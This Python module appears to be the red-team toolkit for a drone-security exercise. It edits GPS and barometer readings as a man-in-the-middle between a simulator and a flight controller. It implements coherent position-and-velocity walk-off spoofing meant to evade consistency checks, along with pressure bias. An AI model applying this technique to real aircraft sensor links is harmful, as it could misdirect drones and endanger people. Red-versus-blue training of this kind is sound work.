"""The spoofer kit: craft your own GPS / barometric sensor-spoofing attack.

You sit on the sensor bus between the simulator and the flight controller -- a
man-in-the-middle forwarder. For every *original* sensor reading you may emit an
edited copy. The organizer's arbiter rebuilds the flight controller's stream from
the originals and lets through only your bounded, rate-limited edits, so you can
never stall or corrupt the feed; what you *can* do is move the reported solution.

You own coherence. A real GPS spoofer moves position, velocity and time together
-- that self-consistency is exactly what defeats a consistency check. This kit
gives you the attacker's vocabulary:

  * `original_measurement(fix)` -- the real reading passing through (not what the
    flight controller believes, and not its EKF estimate: those are downstream).
  * `requested_solution` -- what you are currently asking the receiver to report.
  * `walk_to(n, e, rate)` -- walk the reported position to an offset, keeping the
    velocity consistent (a coherent walk-off). `hold()` / `release()`.
  * `step(n, e)` -- the naive on-ramp: jump the position, leave velocity honest.
    Incoherent, and therefore easy for blue to catch. Learn from it.
  * `set_pressure(hpa)` -- bias barometric pressure; GPS altitude stays honest.
  * raw per-field access via `edit_gps`/`edit_pressure` if you want to hand-roll a
    technique of your own.

Nothing here imports the organizer's code; `demo/red/mitm.py` is the forwarder
that calls this kit, and both are yours to read and rewrite. See the README.
"""
import json
import math
from pathlib import Path

METRES_PER_DEGREE = 111320.0


def _wrap_lon(e7):
    return (e7 + 1_800_000_000) % 3_600_000_000 - 1_800_000_000


def shift(lat_e7, lon_e7, north_m, east_m):
    """A lat/lon in degE7 moved by (north, east) metres."""
    cos_lat = max(math.cos(math.radians(lat_e7 * 1e-7)), 1e-9)
    nlat = min(900_000_000, max(-900_000_000, round(lat_e7 + north_m / METRES_PER_DEGREE * 1e7)))
    return nlat, _wrap_lon(round(lon_e7 + east_m / (METRES_PER_DEGREE * cos_lat) * 1e7))


def _finite(*xs):
    return all(isinstance(x, (int, float)) and math.isfinite(x) for x in xs)


class Spoofer:
    """Your attack intent, and the per-frame edit that realises it. Hold one of
    these in your forwarder and call `edit_gps`/`edit_pressure` for each original
    reading. `walk_to` keeps position and velocity coherent; `step` does not."""

    def __init__(self, rate=1.5):
        self._offset = (0.0, 0.0)     # the position offset you are emitting now (metres)
        self._target = (0.0, 0.0)     # where you are walking it to
        self._rate = float(rate)      # your walk-off rate (m/s); the arbiter also caps it
        self._mode = 'pass'           # pass | walk | step
        self._pressure = 0.0          # barometric bias (hPa)
        self._last_t = None

    # --- intent --------------------------------------------------------------
    def walk_to(self, north_m, east_m, rate=None):
        if not _finite(north_m, east_m):
            return
        self._target, self._mode = (float(north_m), float(east_m)), 'walk'
        if rate is not None and _finite(rate) and rate > 0:
            self._rate = float(rate)

    def step(self, north_m, east_m):
        if _finite(north_m, east_m):
            self._target, self._mode = (float(north_m), float(east_m)), 'step'

    def set_pressure(self, hpa):
        if _finite(hpa):
            self._pressure = float(hpa)

    def hold(self):
        """Stop walking and hold the offset you have reached."""
        self._target = self._offset

    def release(self):
        """Stop attacking: emit the real readings unchanged."""
        self._mode, self._target, self._pressure = 'pass', (0.0, 0.0), 0.0

    @property
    def requested_solution(self):
        return {'mode': self._mode, 'offset_m': [round(x, 2) for x in self._offset],
                'target_m': list(self._target), 'rate_ms': self._rate, 'pressure_hpa': self._pressure}

    @staticmethod
    def original_measurement(fix):
        """The real reading you are about to edit, as a plain dict."""
        return {'lat': fix['lat'] * 1e-7, 'lon': fix['lon'] * 1e-7, 'vn': fix['vn'], 've': fix['ve']}

    # --- per-frame edit ------------------------------------------------------
    def edit_gps(self, fix, t_usec):
        """fix = dict(lat, lon, vn, ve) in raw GPS_INPUT units (degE7, m/s).
        Returns the edited (lat, lon, vn, ve)."""
        dt = 0.0 if self._last_t is None else max(0.0, min(0.5, (t_usec - self._last_t) * 1e-6))
        self._last_t = t_usec
        if self._mode == 'pass':
            self._offset = (0.0, 0.0)
            return fix['lat'], fix['lon'], fix['vn'], fix['ve']
        if self._mode == 'step':
            # The whole offset at once, honest velocity: incoherent, detectable.
            self._offset = self._target
            lat, lon = shift(fix['lat'], fix['lon'], *self._target)
            return lat, lon, fix['vn'], fix['ve']
        # walk: advance the emitted offset toward the target at your rate; the
        # velocity you report is that motion -- so position and velocity agree.
        dn, de = self._target[0] - self._offset[0], self._target[1] - self._offset[1]
        dist = math.hypot(dn, de)
        stepm = self._rate * dt
        vel = (0.0, 0.0)
        if dt > 0 and dist > 0:
            # Include the final partial step, and never announce motion on an
            # initial/repeated timestamp where the position did not advance.
            speed = min(self._rate, dist / dt)
            vel = (dn / dist * speed, de / dist * speed)
            self._offset = self._target if dist <= stepm else (
                self._offset[0] + vel[0] * dt, self._offset[1] + vel[1] * dt)
        lat, lon = shift(fix['lat'], fix['lon'], *self._offset)
        return lat, lon, fix['vn'] + vel[0], fix['ve'] + vel[1]

    def edit_pressure(self, abs_pressure):
        return abs_pressure + self._pressure if self._pressure else abs_pressure

    # --- the provided forwarder's simple control channel ---------------------
    def load(self, path):
        """Apply intent from the control file attack.py writes (ignored if absent
        or malformed). Your own forwarder can skip this and call the methods."""
        try:
            c = json.loads(Path(path).read_text())
        except (OSError, ValueError, TypeError):
            return
        if not isinstance(c, dict):
            return
        mode = c.get('mode')
        if mode == 'walk':
            self.walk_to(c.get('north_m', 0.0), c.get('east_m', 0.0), c.get('rate_ms'))
            self.set_pressure(c.get('pressure_hpa', 0.0))
        elif mode == 'step':
            self.step(c.get('north_m', 0.0), c.get('east_m', 0.0))
            self.set_pressure(c.get('pressure_hpa', 0.0))
        elif mode == 'baro':
            self._mode = 'pass'                     # GPS honest; barometer only
            self.set_pressure(c.get('pressure_hpa', 0.0))
        else:
            # Only walk/step/baro are attacks. "pass", "stop", a missing mode, or
            # anything unrecognised ALL fail safe to clean -- a control file must
            # never leave an attack stuck running. terminal.py seeds attack.json
            # with {"mode":"pass"}, and a student, a stale example, or the seed
            # writing it must forward honest readings, not keep the last attack.
            self.release()
